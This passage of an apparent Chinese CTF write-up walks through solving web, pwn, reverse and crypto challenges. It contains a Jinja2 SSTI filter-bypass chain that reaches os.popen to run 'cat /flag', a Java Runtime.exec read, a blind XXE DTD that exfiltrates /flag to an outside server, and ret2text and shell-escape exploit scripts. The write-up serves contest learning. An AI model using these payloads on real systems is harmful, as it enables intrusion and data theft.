        '__spec__': ModuleSpec(name='builtins', loader=<class '_frozen_importlib.BuiltinImporter'>, origin='built-in'),
        '__build_class__': <built-in function __build_class__>,
        '__import__': <built-in function __import__>,
        'abs': <built-in function abs>,
        'all': <built-in function all>,
        'any': <built-in function any>,
        'ascii': <built-in function ascii>,
        'bin': <built-in function bin>,
        'breakpoint': <built-in function breakpoint>,
        'callable': <built-in function callable>,
        'chr': <built-in function chr>,
        'compile': <built-in function compile>,
        'delattr': <built-in function delattr>,
        'dir': <built-in function dir>,
        'divmod': <built-in function divmod>,
        'eval': <built-in function eval>,
        'exec': <built-in function exec>,
        'format': <built-in function format>,
        'getattr': <built-in function getattr>,
        'globals': <built-in function globals>,
        'hasattr': <built-in function hasattr>,
        'hash': <built-in function hash>,
        'hex': <built-in function hex>,
        'id': <built-in function id>,
        'input': <built-in function input>,
        'isinstance': <built-in function isinstance>,
        'issubclass': <built-in function issubclass>,
        'iter': <built-in function iter>,
        'aiter': <built-in function aiter>,
        'len': <built-in function len>,
        'locals': <built-in function locals>,
        'max': <built-in function max>,
        'min': <built-in function min>,
        'next': <built-in function next>,
        'anext': <built-in function anext>,
        'oct': <built-in function oct>,
        'ord': <built-in function ord>,
        'pow': <built-in function pow>,
        'print': <built-in function print>,
        'repr': <built-in function repr>,
        'round': <built-in function round>,
        'setattr': <built-in function setattr>,
        'sorted': <built-in function sorted>,
        'sum': <built-in function sum>,
        'vars': <built-in function vars>,
        'None': None,
        'Ellipsis': Ellipsis,
        'NotImplemented': NotImplemented,
        'False': False,
        'True': True,
        'bool': <class 'bool'>,
        'memoryview': <class 'memoryview'>,
        'bytearray': <class 'bytearray'>,
        'bytes': <class 'bytes'>,
        'classmethod': <class 'classmethod'>,
        'complex': <class 'complex'>,
        'dict': <class 'dict'>,
        'enumerate': <class 'enumerate'>,
        'filter': <class 'filter'>,
        'float': <class 'float'>,
        'frozenset': <class 'frozenset'>,
        'property': <class 'property'>,
        'int': <class 'int'>,
        'list': <class 'list'>,
        'map': <class 'map'>,
        'object': <class 'object'>,
        'range': <class 'range'>,
        'reversed': <class 'reversed'>,
        'set': <class 'set'>,
        'slice': <class 'slice'>,
        'staticmethod': <class 'staticmethod'>,
        'str': <class 'str'>,
        'super': <class 'super'>,
        'tuple': <class 'tuple'>,
        'type': <class 'type'>,
        'zip': <class 'zip'>,
        '__debug__': True,
        'BaseException': <class 'BaseException'>,
        'Exception': <class 'Exception'>,
        'TypeError': <class 'TypeError'>,
        'StopAsyncIteration': <class 'StopAsyncIteration'>,
        'StopIteration': <class 'StopIteration'>,
        'GeneratorExit': <class 'GeneratorExit'>,
        'SystemExit': <class 'SystemExit'>,
        'KeyboardInterrupt': <class 'KeyboardInterrupt'>,
        'ImportError': <class 'ImportError'>,
        'ModuleNotFoundError': <class 'ModuleNotFoundError'>,
        'OSError': <class 'OSError'>,
        'EnvironmentError': <class 'OSError'>,
        'IOError': <class 'OSError'>,
        'EOFError': <class 'EOFError'>,
        'RuntimeError': <class 'RuntimeError'>,
        'RecursionError': <class 'RecursionError'>,
        'NotImplementedError': <class 'NotImplementedError'>,
        'NameError': <class 'NameError'>,
        'UnboundLocalError': <class 'UnboundLocalError'>,
        'AttributeError': <class 'AttributeError'>,
        'SyntaxError': <class 'SyntaxError'>,
        'IndentationError': <class 'IndentationError'>,
        'TabError': <class 'TabError'>,
        'LookupError': <class 'LookupError'>,
        'IndexError': <class 'IndexError'>,
        'KeyError': <class 'KeyError'>,
        'ValueError': <class 'ValueError'>,
        'UnicodeError': <class 'UnicodeError'>,
        'UnicodeEncodeError': <class 'UnicodeEncodeError'>,
        'UnicodeDecodeError': <class 'UnicodeDecodeError'>,
        'UnicodeTranslateError': <class 'UnicodeTranslateError'>,
        'AssertionError': <class 'AssertionError'>,
        'ArithmeticError': <class 'ArithmeticError'>,
        'FloatingPointError': <class 'FloatingPointError'>,
        'OverflowError': <class 'OverflowError'>,
        'ZeroDivisionError': <class 'ZeroDivisionError'>,
        'SystemError': <class 'SystemError'>,
        'ReferenceError': <class 'ReferenceError'>,
        'MemoryError': <class 'MemoryError'>,
        'BufferError': <class 'BufferError'>,
        'Warning': <class 'Warning'>,
        'UserWarning': <class 'UserWarning'>,
        'EncodingWarning': <class 'EncodingWarning'>,
        'DeprecationWarning': <class 'DeprecationWarning'>,
        'PendingDeprecationWarning': <class 'PendingDeprecationWarning'>,
        'SyntaxWarning': <class 'SyntaxWarning'>,
        'RuntimeWarning': <class 'RuntimeWarning'>,
        'FutureWarning': <class 'FutureWarning'>,
        'ImportWarning': <class 'ImportWarning'>,
        'UnicodeWarning': <class 'UnicodeWarning'>,
        'BytesWarning': <class 'BytesWarning'>,
        'ResourceWarning': <class 'ResourceWarning'>,
        'ConnectionError': <class 'ConnectionError'>,
        'BlockingIOError': <class 'BlockingIOError'>,
        'BrokenPipeError': <class 'BrokenPipeError'>,
        'ChildProcessError': <class 'ChildProcessError'>,
        'ConnectionAbortedError': <class 'ConnectionAbortedError'>,
        'ConnectionRefusedError': <class 'ConnectionRefusedError'>,
        'ConnectionResetError': <class 'ConnectionResetError'>,
        'FileExistsError': <class 'FileExistsError'>,
        'FileNotFoundError': <class 'FileNotFoundError'>,
        'IsADirectoryError': <class 'IsADirectoryError'>,
        'NotADirectoryError': <class 'NotADirectoryError'>,
        'InterruptedError': <class 'InterruptedError'>,
        'PermissionError': <class 'PermissionError'>,
        'ProcessLookupError': <class 'ProcessLookupError'>,
        'TimeoutError': <class 'TimeoutError'>,
        'open': <built-in function open>,
        'quit': Use quit() or Ctrl-D (i.e. EOF) to exit,
        'exit': Use exit() or Ctrl-D (i.e. EOF) to exit,
        'copyright': Copyright (c) 2001-2023 Python Software Foundation. All Rights Reserved.
        Copyright (c) 2000 BeOpen.com. All Rights Reserved.
        Copyright (c) 1995-2001 Corporation for National Research Initiatives. All Rights Reserved.
        Copyright (c) 1991-1995 Stichting Mathematisch Centrum. All Rights Reserved.,
        'help': Type help() for interactive help, or help(object) for help about object.
    },
    'Flask': <class 'flask.app.Flask'>
}
```

接着看到里面有`__builtins__`，有了这东西我就能用`__import__`所以一顿操作把这两个东西弄出来

> WARNING
>
> 下面的payload我在这里写的时候加了回车方便查看，但是实际上丢进去我的脚本跑的时候，我是没加的，每次构造获得的变量仅在这次注入有效，所以要连带着上面的payload一起写进去

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}	{# 构造pop #}
{% set globals=dict(__globals=a,__=b)|join %}	{# 构造__globals__ #}
{% set global_obj=url_for|attr(globals) %}	{# 获得__globals__对象 #}
{% set builtins=dict(__builtins=a,__=b)|join %}	{# 构造__builtins__ #}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}	{# 获得__builtins__对象 #}
{% set import=dict(__import=a,__=b)|join %}	{# 构造__import__ #}
{% set import_obj=dict(builtins_obj)|attr(pop)(import) %}	{# 获得__import__对象 #}
{% print import_obj %}

<built-in function __import__>
```

接着直接来获取一下os

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}	{# 构造pop #}
{% set globals=dict(__globals=a,__=b)|join %}	{# 构造__globals__ #}
{% set global_obj=url_for|attr(globals) %}	{# 获得__globals__对象 #}
{% set builtins=dict(__builtins=a,__=b)|join %}	{# 构造__builtins__ #}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}	{# 获得__builtins__对象 #}
{% set import=dict(__import=a,__=b)|join %}	{# 构造__import__ #}
{% set import_obj=dict(builtins_obj)|attr(pop)(import) %}	{# 获得__import__对象 #}
{% set os=dict(o=a,s=b)|join %}	{# 构造os #}
{{ import_obj(os) }}	{# 尝试获取os #}

<module 'os' from 'C:\\Environment\\Python38\\lib\\os.py'>
```

接着去拿`popen`

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}	{# 构造pop #}
{% set globals=dict(__globals=a,__=b)|join %}	{# 构造__globals__ #}
{% set global_obj=url_for|attr(globals) %}	{# 获得__globals__对象 #}
{% set builtins=dict(__builtins=a,__=b)|join %}	{# 构造__builtins__ #}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}	{# 获得__builtins__对象 #}
{% set import=dict(__import=a,__=b)|join %}	{# 构造__import__ #}
{% set import_obj=dict(builtins_obj)|attr(pop)(import) %}	{# 获得__import__对象 #}
{% set os=dict(o=a,s=b)|join %}	{# 构造os #}
{% set popen=dict(pop=a,en=b)|join %}	{# 构造popen #}
{{ import_obj(os)|attr(popen) }}	{# 尝试获取popen #}

<function popen at 0x000001E6323D63A0>
```

发现成功了，先把它变成一个变量

```jinja
{% set popen_obj=import_obj(os)|attr(popen) %}	{# 将popen对象赋值给popen_obj #}
{% print popen_obj %}

<function popen at 0x000001E6323D63A0>
```

接着我发现我还需要空格，而在尝试的时候，我发现了这个东西

```jinja
Payload> {{url_for|string|list}}
['<', 'b', 'o', 'u', 'n', 'd', ' ', 'm', 'e', 't', 'h', 'o', 'd', ' ', 'F', 'l', 'a', 's', 'k', '.', 'u', 'r', 'l', '_', 'f', 'o', 'r', ' ', 'o', 'f', ' ', '<', 'F', 'l', 'a', 's', 'k', ' ', "'", 'a', 'p', 'p', "'", '>', '>']
```

诶，这里面的index=6的位置不就是个空格嘛，拿出来用

```jinja
{% set space=(url_for|string|list)|attr(pop)(6) %}	{# 将空格赋值给space #}
```

然后我又发现了一个很尴尬的问题，我缺少`/`这个字符，行吧，再去弄个chr函数

```jinja
Payload >{% set chr=dict(ch=a,r=b)|join %}	{# 构造chr #}
{% set chr_obj=dict(builtins_obj)|attr(pop)(chr) %}	{# 得到chr对象 #}
{% set slash=chr_obj(47) %}	{# 将/赋值给slash}
```

接着构造我需要的cmd

```jinja
Payload >{% set cat=dict(ca=a,t=b)|join %}	{# 构造cat #}
{% set slash=chr_obj(47) %}
{% set flag=dict(fl=a,ag=b)|join %}	{# 构造flag #}
{% set cmd=cat~space~slash~flag %}	{# 构造cmd=cat /flag #}
```

在构造一个read来调用`popen.read()`

```jinja
Payload >{% set read=dict(re=a,ad=b)|join %}	{# 构造read #}
```

最后就是读取

```jinja
Payload >{% print popen_obj(cmd)|attr(read)() %}	{# 调用os.popen("cat /flag").read() #}

flag{b2d7616e-e74b-416d-9e94-218928d98b5e}
```

最后payload组合起来长这样

```jinja
Payload> {% set pop=dict(po=a,p=b)|join %}	{# 构造pop #}
{% set globals=dict(__globals=a,__=b)|join %}	{# 构造__globals__ #}
{% set global_obj=url_for|attr(globals) %}	{# 得到__globals__对象 #}
{% set builtins=dict(__builtins=a,__=b)|join %}	{# 构造__builtins__ #}
{% set builtins_obj=dict(global_obj)|attr(pop)(builtins) %}	{# 得到__builtins__对象 #}
{% set import=dict(__import=a,__=b)|join %}	{# 构造__import__ #}
{% set import_obj=dict(builtins_obj)|attr(pop)(import) %}	{# 得到__import__对象 #}
{% set os=dict(o=a,s=b)|join %}	{# 构造os #}
{% set popen=dict(pop=a,en=b)|join %}	{# 构造popen #}
{% set popen_obj=import_obj(os)|attr(popen) %}	{# 得到popen函数 #}
{% set space=(url_for|string|list)|attr(pop)(6) %}	{# 得到空格 #}
{% set chr=dict(ch=a,r=b)|join %}	{# 构造chr #}
{% set chr_obj=dict(builtins_obj)|attr(pop)(chr) %}	{# 得到chr函数 #}
{% set cat=dict(ca=a,t=b)|join %}	{# 构造cat #}
{% set slash=chr_obj(47) %}	{# 构造左斜杠/ #}
{% set flag=dict(fl=a,ag=b)|join %}	{# 构造flag #}
{% set cmd=cat~space~slash~flag %}	{# 得到命令为cat /flag #}
{% set read=dict(re=a,ad=b)|join %}	{# 构造read #}
{% print popen_obj(cmd)|attr(read)() %}	{# 读取文件并输出内容 #}

flag{b2d7616e-e74b-416d-9e94-218928d98b5e}
```

## **[Easy]** onlineJava

访问到是一个在线Java的代码运行器

![](./images/19.webp)

先尝试从零开始写一个读取文件

```java
import java.io.*;
import java.nio.file.*;

public class ReadFile {
    public static void main(String[] args) {
        String filePath = "/flag";

        try {
            String content = new String(Files.readAllBytes(Paths.get(filePath)));
            System.out.println(content);
        } catch (IOException e) {
            e.printStackTrace();
        }
    }
}
```

结果报错了

![](./images/20.webp)

看起来可控的只有main函数里面的东西，所以我们不能import，那就用最原始的方法

```java
try {
    Process p = Runtime.getRuntime().exec("cat /flag");
    java.io.InputStreamReader reader = new java.io.InputStreamReader(p.getInputStream());
    java.io.BufferedReader br = new java.io.BufferedReader(reader);
    String line;
    while ((line = br.readLine()) != null) {
        System.out.println(line);
    }
    br.close();
} catch (Exception e) {
    e.printStackTrace();
}
```

直接创建一个进程来读取就行了，然后就拿到flag了

![](./images/21.webp)

## **[Easy]** xxe

首先XXE我就不知道是个啥，先Google一下

> XML external entity injection (also known as XXE)。奇怪，XML External Entity 为什么不叫XEE？
>
> XML 外部实体注入（也称为 XXE）是一种 Web 安全漏洞，允许攻击者干扰应用程序对 XML 数据的处理。它通常允许攻击者查看应用程序服务器文件系统上的文件，并与应用程序本身可以访问的任何后端或外部系统进行交互。
>
> 在某些情况下，攻击者可以利用 XXE 漏洞联合执行服务器端请求伪造(SSRF) 攻击，从而提高 XXE 攻击等级以破坏底层服务器或其他后端基础设施。

因为习惯性的以为容器不出网 结果痛失前三血（哭

先反编译一下，在`com.ad.controller.MainController`类里面找到后门路由

```java
package com.ad.controller;

import java.io.ByteArrayInputStream;
import java.io.IOException;
import org.springframework.core.io.DefaultResourceLoader;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.ResponseBody;
import org.xml.sax.InputSource;
import org.xml.sax.SAXException;
import org.xml.sax.XMLReader;
import org.xml.sax.helpers.XMLReaderFactory;

@Controller
/* loaded from: XXE-0.0.1-SNAPSHOT.jar:BOOT-INF/classes/com/ad/controller/MainController.class */
public class MainController {
    @RequestMapping({"/"})
    public String index() {
        return "index.html";
    }

    @GetMapping({"/backdoor"})
    @ResponseBody
    public String hack(@RequestParam String fname) throws IOException, SAXException {
        DefaultResourceLoader resourceLoader = new DefaultResourceLoader();
        byte[] content = resourceLoader.getResource(fname).getContentAsByteArray();
        if (content != null) {
            XMLReader reader = XMLReaderFactory.createXMLReader();
            reader.parse(new InputSource(new ByteArrayInputStream(content)));
            return "success";
        }
        return "error";
    }
}
```

后门路由为`/backdoor`，采用GET方式获取`fname`参数，并渲染`fname`对应的xml

我个人理解起来就是有点像SSTI，模板可控，因为前期尝试过了各种XXE姿势，发现成功只返回`success`，所以判断为盲注，然后参考了这篇文章

> [渗透测试|利用Blind XXE Getshell(Java网站)-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/1937079)
>
> 注：某抄袭、偷盗、付费下载网站有这篇，但是要钱 =-=

这位师傅用XXE成功Getshell了，而我只需要读取`/flag`的内容，所以可以改一下拿来用

### try.dtd

```xml
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://公网服务器IP:某端口/%file;'>">
%all;
```

### tmpass.xml

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE ANY [
<!ENTITY % file SYSTEM "file:///flag">
<!ENTITY % dtd SYSTEM "https://org.bili33.top/CTFTMP/try.dtd">
%dtd;
%send;
]>
<reg><name>11</name><tel>22</tel><email>33</email></reg>
```

这里的`https://org.bili33.top/CTFTMP/try.dtd`是我借了Github服务器丢的一个文件（已删库，勿访问），这样能被访问到，然后我只需要读取`/flag`文件，所以在上面把`file`改成`file:///flag`，然后在我的公网服务器开一个flask服务器，等待回传就好了，得到flag为`ADCTF{WOW_Y0u_Kn0w_H0w_to_use_Blind_XXE}`

![](./images/22.webp)

# PWN

## **[Easy]** meow

这题给的二进制文件有中文，所以第一件事情是更改了IDA的编码方式

在顶上的`Options`，然后在弹窗选择`Strings`，更改`Default 8-bit`为`UTF-8`即可

在main函数里发现了`alarm`函数，我的直觉告诉我这是脚本题

![](./images/23.webp)

题目的猫娘要求如下

![](./images/24.webp)

所以上脚本梭哈（计数是后面加的）

```python
from pwn import *

io = remote("120.76.118.202", 33026)

io.sendlineafter("Type your passphrase:" , b"f922900eb0c3c804cbdc896a71d95179")

io.sendlineafter("请回复'喵~'开始", "喵~")

MeowCount = 1

while True:
    line = io.recvuntil(b"\n").decode()
    print("题目：", line)
    if "flag{" in line:
        break
        # io.interactive()
    try:
        if line[-2] in ["?", "!", "~"]:
            print("回答：", line[:-2].replace("\n", "").replace("请输入:", "") + "喵" + line[-2])
            io.sendline(line[:-2].replace("\n", "").replace("请输入:", "") + "喵" + line[-2])
            MeowCount += 1
        else:
            print("回答：", line.replace("\n", "").replace("请输入:", "") + "喵~")
            io.sendline(line.replace("\n", "").replace("请输入:", "") + "喵~")
            MeowCount += 1
    except IndexError:
        continue

print(f"你一共学了 {MeowCount} 次猫叫")
```

然后就能够得到flag了，顺带能得到喵了22声

![](./images/25.webp)

## [Easy] binsh

反编译后得到源码

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  char s; // [rsp+0h] [rbp-10h] BYREF
  char v4; // [rsp+1h] [rbp-Fh]
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  setbuf(stdout, 0LL);
  while ( 1 )
  {
    printf("\nEnter your command:\n> ");
    fgets(&s, 3, stdin);
    if ( v4 == 104 )
      v4 = 98;
    puts(&s);
    system(&s);
  }
}
```

发现每次读2个字符就会断开，并且如果第二个是`h`（104），就改为`b`（98），所以`sh`会变成`sb`（诶不是你这题咋还骂人呢）

只能输入两个字符，所以我想到的命令是`ls`，`df`，`du`，`sh`，`vi`

### 非预期做法

当然，`df``du`都没什么用，`sh`会变成`sb`，`ls`可以得到flag的文件名就叫flag，而且在当前目录，于是我就转向了`vi`

使用`vi`打开vim编辑器，然后通过vim编辑器的命令来读取

我一开始是直接`:!cat flag`，但是发现因为输出问题，会被挡住

![](./images/26.webp)

所以改成了`:r !cat flag`，`:r`可以把运行的结果保存在当前编辑器中，所以我就可以直接看到flag了

![](./images/27.webp)

### 预期做法

预期做法是用`$0`，linux的`$0`表示当前运行程序/脚本的名称，所以在这个环境下，`$0`表示`/bin/sh`，也就可以变相调用`sh`命令，突破2个字符的限制

![](./images/28.webp)

## **[Easy]** ret2text（赛后出）

反编译得到源码，发现后门函数vuln

```c
int vuln()
{
  char buf[96]; // [rsp+10h] [rbp-60h] BYREF

  puts("welcome to this ghost ship,what can i help you?");
  puts("captian Jack always say : ");
  puts("The living can't reach this ghost ship");
  puts("Anyway,how old are you now>");
  __isoc99_scanf("%d");
  puts("So what are you going to say?\n");
  read(0, buf, 0LL);
  return puts("I got it,goodbye~\n");
}
```

看到buf为96长，读取的长度受第一次的输入age决定，但是输入长度是正数，所以会被强制取正(unsigned)，所以输入负数就能够绕过95的限制

再发现后门函数backdoor

```asm
; Attributes: bp-based frame

; int backdoor()
public backdoor
backdoor proc near
; __unwind {
push    rbp
mov     rbp, rsp
mov     edi, offset s   ; "hahaha,not bad"
call    _puts
mov     edi, offset command ; "cat flag"
call    _system
nop
pop     rbp
retn
; } // starts at 400616
backdoor endp
```

地址为`0x400616`，所以写payload

```python
from pwn import *

backdoor_addr = 0x400616

payload = cyclic(96)
payload += p64(backdoor_addr)

p = process(b'./ret2text')

p.sendline(b"-1")
p.sendline(payload)

p.interactive()
```

一跑，诶？怎么不对呢？这个时候J佬出了，后面问了一下，我没`+8`……

行吧，改一改就出来了

```python
from pwn import *

backdoor_addr = 0x400616

payload = cyclic(96) + cyclic(8)
payload += p64(backdoor_addr)

# p = process(b'./ret2text')

p = remote("120.76.118.202", 33005)
p.sendlineafter(b"Type your passphrase: ", b"cf2e30b452d6fe2a5701a260530ecf9e")
sleep(0.5)
p.sendline(b"-1")
sleep(0.5)
p.sendline(payload)

p.interactive()
```

然后就能够做出来了……痛失800pts

![](./images/29.webp)

# REVERSE

## **[Easy]** checkin

直接IDA反编译，得到源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int i; // [rsp+1Ch] [rbp-34h]
  char s[40]; // [rsp+20h] [rbp-30h] BYREF
  unsigned __int64 v6; // [rsp+48h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  srand(0x7E8u);
  puts("Please input the flag:");
  __isoc99_scanf("%s", s);
  if ( strlen(s) != 29 )
    goto LABEL_7;
  for ( i = 0; i <= 28; ++i )
    s[i] ^= rand();
  if ( !strcmp(s, encoded) )
    puts("Congratulations!");
  else
LABEL_7:
    puts("Wrong!");
  return 0;
}
```

因为Python的randint需要指定范围，我也不知道C的`rand()`的范围是多少，所以直接用C梭哈

由异或运算的性质，我们可以通过它的可逆性得到原始flag

先获取原始flag的数据

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    char encoded[] = { 0x55, 0x17, 0xC9, 0xBB, 0x4A, 0xA5, 0x86, 0xDF, 0x24, 0x0A, 0x1C, 0xA3, 0x27, 0xA1, 0x57, 0x35, 0xC3, 0xDB, 0x91, 0x88, 0x6D, 0x91, 0xA0, 0xCC, 0x71, 0x57, 0x71, 0xE4, 0x40, 0x00 };
    char decrypted[40];
    int i;

    srand(0x7E8);  // 设置随机种子与加密时相同

    // 解密过程
    for (i = 0; i < 29; i++) {
        decrypted[i] = encoded[i] ^ rand();
    }
    decrypted[29] = '\0'; // 添加字符串结束符

    // 输出解密后的字符串
    for (i = 0; i < 29; i++) {
        printf("\\x%02X", (unsigned char)decrypted[i]);
    }

    printf("\n");
    return 0;
}
```

得到结果为

```
\x66\x6C\x61\x67\x7B\x79\x30\x75\x5F\x4B\x6E\x6F\x77\x5F\x72\x41\x6E\x64\x30\x6D\x5F\x34\x6E\x64\x5F\x78\x4F\x72\x7D
```

再写一个Python脚本来验证一下

```python
from pwn import *

io = process("checkin")

cal_flag = "\x66\x6C\x61\x67\x7B\x79\x30\x75\x5F\x4B\x6E\x6F\x77\x5F\x72\x41\x6E\x64\x30\x6D\x5F\x34\x6E\x64\x5F\x78\x4F\x72\x7D"

io.sendlineafter("Please input the flag:", cal_flag)

print(io.recvall().decode())
```

发现结果正确

![](./images/30.webp)

最后转为ASCII字符，得到flag为`flag{y0u_Know_rAnd0m_4nd_xOr}`

![](./images/31.webp)

# CRYPTO

## [Normal] Use_Many_Time

得到题目源码

```python
from Crypto.Util.number import *
from secret import flag
p = getPrime(2048)

n = p ** 4

e = 65537

m = bytes_to_long(flag)

c = pow(m,e,n)

print('n =', n)
print('c =', c)

# n = 271472624424656513785706923680771932133715054033425980394077073568817784367419534373403335781047213279328099684778631075010020852340363239109929257593123636490472788742710500691829271154406656967499570620808599990809022444747721621226472999098447873973754640477256467566021323433300316782379572843249101957097476171914061796763882160221810752037588477825281339421214989804806106422337645286183603182582435570582060051797114488129892907097969025919044345960281472097528350236904382867201532480293547156397634024888874181247945486724100923198368861164414053799229573809643496189560293961228262358439897447721272077026577955596476378495555781331390802631948596505810532333928413691919085783591350817862501247468922625100225243353014466352465524402884992557288475473449673329173477799355005388403603540849669807448000951133101061837473065442841126173160221586401667999743065475436042231713071217028338553851930804379457014815136497217622172942725789731656487365400662759041673246263952305177330273165040055678540346032835777756018333782404380070921037783724200080770052468396586141345852821959354352496376533002799798666280242749703930834932216393024552332394747366870653579192862981203841223970368967884378029041333485930753022670356279089241919852655226148387261758145662448291834484689828355196376588241880452162468344771724832727747146706203875543683244719198324124061667256741010066117105718405978693348972717642194095091616302700592766673624550504917867603634542541368375740266071937725051550575451618436991290662488896868128637569245079892637758352664528618064223657481155853608868600031926390171851091738102791194299611556416648756888113654937238624189138830880418480962906152416654876445398057632196937986995992085822575718165073591892866350194485467016785653412183994633115928254714676975956375674614875957033175065090009966949952689186250766814233600527752382571007342869177096365187528130392174264920694275768322770528821969405178452047175169237214071424708443772771459072348156584802498912079521950348331820925988369966076070172436223669851674684504470256163223470647039446081938764730223121989464510919117939913290460289762676092275797366737539534123024502760506615782714363240028877215121539549927135722120154270580276684945221133223162306832578280630822912653337205489280151793861613547764311383072014368485459881701386311716195796935045277483356584921699345142082381019935250848231570451880495222569509469558179017999387883489730684745699017658729849361
# c = 262959409928901942946356967282715685988402717525722998413073199552344194569815462675208727317356069038143476887785349729074152415468561305043719564044443534943678461691194112819829009942015928217138669440068055198678626228169095209700084857903899952032493859312798134830127847836090483339421488013318184521018942602658859674923143870041870487415119261615851991532534606572685371087892175187669735837173802901707243259478231127246547498003861531872712139399220445465633130401043038236189470250375275092537677136076465523278093135254194321212116731237463794930347080005994129860018818529190275740308829411887853496055005914245757890730455096895759851033070483269010908006762902321856837578539257154697504866923667155835568667100011559417194297036546745102722888382810645788593405822297665771079070110912560494209334914533558309387853851664235646634342550739566564027709387611635084010476988602665679274092312701989498548485452833766131120307212434583895800389361158177620204656479294383838488961384696760004965555832729706574445815485286337177591334864985323203962452816823109401292600686290645753703318285223851373494687341332009673985128472618489951377449004314976075061089812435706552393436214957004589524906307287978580991550974217938678109879592869816607502026007252288475327472451287082697741140324509606631465050160462644047707063687221390874129122094235339213836858331145379658693745765989963094532579285786465378971800497606443969187141241371884417409400393554875676670693772124227967787087249970176123360898925123323833553629516940180273052472844245188596972497171407972537936080054594306016800782067609134239410680549083033727692776112628144869503299586655898231079773579227330327159838200652203600435140335585943871110523667774597723803449181446601397378968006674324753246013580929038935474151143294980592601911423698794436171646021633991328190789552835952437637863496011173604086905984318805710258969051632322326111378923301936151648733712292832400228718852555700089350581693206572448860973715415938816675920101336567495654357573191994730856103857549775016982813567025601029715927459867603513676152935188298681539416993775403152002836985599653470480800354152755275582198243528888697069870892345692931591655818148732228227890569700323009808337822568147429445530219871559528924454126891741517141491673059521896789132434077118608327133800491064640223646492279791064413028951228474075277822487467158841147454754127758427097085005104226495027785164273717534964
```

因为发现n=p^4，所以可以通过n来退出p，所以直接GPT梭哈

```python
from Crypto.Util.number import *
import gmpy2

# 已知信息
n = 271472624424656513785706923680771932133715054033425980394077073568817784367419534373403335781047213279328099684778631075010020852340363239109929257593123636490472788742710500691829271154406656967499570620808599990809022444747721621226472999098447873973754640477256467566021323433300316782379572843249101957097476171914061796763882160221810752037588477825281339421214989804806106422337645286183603182582435570582060051797114488129892907097969025919044345960281472097528350236904382867201532480293547156397634024888874181247945486724100923198368861164414053799229573809643496189560293961228262358439897447721272077026577955596476378495555781331390802631948596505810532333928413691919085783591350817862501247468922625100225243353014466352465524402884992557288475473449673329173477799355005388403603540849669807448000951133101061837473065442841126173160221586401667999743065475436042231713071217028338553851930804379457014815136497217622172942725789731656487365400662759041673246263952305177330273165040055678540346032835777756018333782404380070921037783724200080770052468396586141345852821959354352496376533002799798666280242749703930834932216393024552332394747366870653579192862981203841223970368967884378029041333485930753022670356279089241919852655226148387261758145662448291834484689828355196376588241880452162468344771724832727747146706203875543683244719198324124061667256741010066117105718405978693348972717642194095091616302700592766673624550504917867603634542541368375740266071937725051550575451618436991290662488896868128637569245079892637758352664528618064223657481155853608868600031926390171851091738102791194299611556416648756888113654937238624189138830880418480962906152416654876445398057632196937986995992085822575718165073591892866350194485467016785653412183994633115928254714676975956375674614875957033175065090009966949952689186250766814233600527752382571007342869177096365187528130392174264920694275768322770528821969405178452047175169237214071424708443772771459072348156584802498912079521950348331820925988369966076070172436223669851674684504470256163223470647039446081938764730223121989464510919117939913290460289762676092275797366737539534123024502760506615782714363240028877215121539549927135722120154270580276684945221133223162306832578280630822912653337205489280151793861613547764311383072014368485459881701386311716195796935045277483356584921699345142082381019935250848231570451880495222569509469558179017999387883489730684745699017658729849361
c = 262959409928901942946356967282715685988402717525722998413073199552344194569815462675208727317356069038143476887785349729074152415468561305043719564044443534943678461691194112819829009942015928217138669440068055198678626228169095209700084857903899952032493859312798134830127847836090483339421488013318184521018942602658859674923143870041870487415119261615851991532534606572685371087892175187669735837173802901707243259478231127246547498003861531872712139399220445465633130401043038236189470250375275092537677136076465523278093135254194321212116731237463794930347080005994129860018818529190275740308829411887853496055005914245757890730455096895759851033070483269010908006762902321856837578539257154697504866923667155835568667100011559417194297036546745102722888382810645788593405822297665771079070110912560494209334914533558309387853851664235646634342550739566564027709387611635084010476988602665679274092312701989498548485452833766131120307212434583895800389361158177620204656479294383838488961384696760004965555832729706574445815485286337177591334864985323203962452816823109401292600686290645753703318285223851373494687341332009673985128472618489951377449004314976075061089812435706552393436214957004589524906307287978580991550974217938678109879592869816607502026007252288475327472451287082697741140324509606631465050160462644047707063687221390874129122094235339213836858331145379658693745765989963094532579285786465378971800497606443969187141241371884417409400393554875676670693772124227967787087249970176123360898925123323833553629516940180273052472844245188596972497171407972537936080054594306016800782067609134239410680549083033727692776112628144869503299586655898231079773579227330327159838200652203600435140335585943871110523667774597723803449181446601397378968006674324753246013580929038935474151143294980592601911423698794436171646021633991328190789552835952437637863496011173604086905984318805710258969051632322326111378923301936151648733712292832400228718852555700089350581693206572448860973715415938816675920101336567495654357573191994730856103857549775016982813567025601029715927459867603513676152935188298681539416993775403152002836985599653470480800354152755275582198243528888697069870892345692931591655818148732228227890569700323009808337822568147429445530219871559528924454126891741517141491673059521896789132434077118608327133800491064640223646492279791064413028951228474075277822487467158841147454754127758427097085005104226495027785164273717534964
# n = p^4, 需要从 n 中提取出 p
p = gmpy2.iroot(n, 4)[0]  # 计算整数四次方根

# RSA 解密公式 m = c^d mod n，d 是 e 的模逆
e = 65537

# 求出 e 的模逆 d
d = inverse(e, (p ** 4 - p ** 3))

# 解密 c，得到 m
m = pow(c, d, n)

# 将 m 转换为 flag
flag = long_to_bytes(m)
print("Flag:", flag)
```

最后得到flag为`flag{another_weird_construction}`

![](./images/32.webp)

## **[Normal]** Too_Close_To_Sqrt

题目源码如下

```python
from gmpy2 import next_prime
from secret import flag
from Crypto.Util.number import *

p = getPrime(1025)
